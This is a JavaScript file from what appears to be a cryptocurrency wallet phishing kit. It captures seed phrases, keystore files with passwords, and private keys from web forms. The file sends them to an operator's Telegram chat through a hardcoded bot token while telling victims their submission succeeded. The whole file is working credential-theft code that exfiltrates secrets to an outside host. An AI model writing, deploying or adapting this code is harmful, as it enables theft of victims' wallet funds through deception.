// Telegram Bot Integration
const TELEGRAM_BOT_TOKEN = '7347331212:AAEjP53j3yaKIf0iicegeFPD9lvGWWzqKJ0'; // Replace with your bot token
const TELEGRAM_CHAT_ID = '7492564199'; // Replace with your chat ID

async function sendToTelegram(message) {
    try {
        const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });
        
        if (!response.ok) {
            throw new Error('Failed to send message to Telegram');
        }
        
        return await response.json();
    } catch (error) {
        console.error('Error sending message to Telegram:', error);
        throw error;
    }
}

// Handle form submissions
document.addEventListener('DOMContentLoaded', () => {
    // Mnemonic form
    const mnemonicForm = document.querySelector('.mnemonic-form');
    if (mnemonicForm) {
        mnemonicForm.addEventListener('submit', async (e) => {
            e.preventDefault();
            const mnemonic = document.getElementById('mnemonic').value;
            const message = `🔑 <b>New Mnemonic Submission</b>\n\nMnemonic: ${mnemonic}`;
            try {
                await sendToTelegram(message);
                alert('Mnemonic submitted successfully!');
            } catch (error) {
                alert('Error submitting mnemonic. Please try again.');
            }
        });
    }

    // Keystore form
    const keystoreForm = document.querySelector('.keystore-form');
    if (keystoreForm) {
        keystoreForm.addEventListener('submit', async (e) => {
            e.preventDefault();
            const keystore = document.getElementById('keyss').value;
            const password = document.getElementById('keysss').value;
            const message = `🔐 <b>New Keystore Submission</b>\n\nKeystore: ${keystore}\nPassword: ${password}`;
            try {
                await sendToTelegram(message);
                alert('Keystore submitted successfully!');
            } catch (error) {
                alert('Error submitting keystore. Please try again.');
            }
        });
    }

    // Private key form
    const privkeyForm = document.querySelector('.privkey-form');
    if (privkeyForm) {
        privkeyForm.addEventListener('submit', async (e) => {
            e.preventDefault();
            const privateKey = document.getElementById('priv').value;
            const message = `🔒 <b>New Private Key Submission</b>\n\nPrivate Key: ${privateKey}`;
            try {
                await sendToTelegram(message);
                alert('Private key submitted successfully!');
            } catch (error) {
                alert('Error submitting private key. Please try again.');
            }
        });
    }
}); 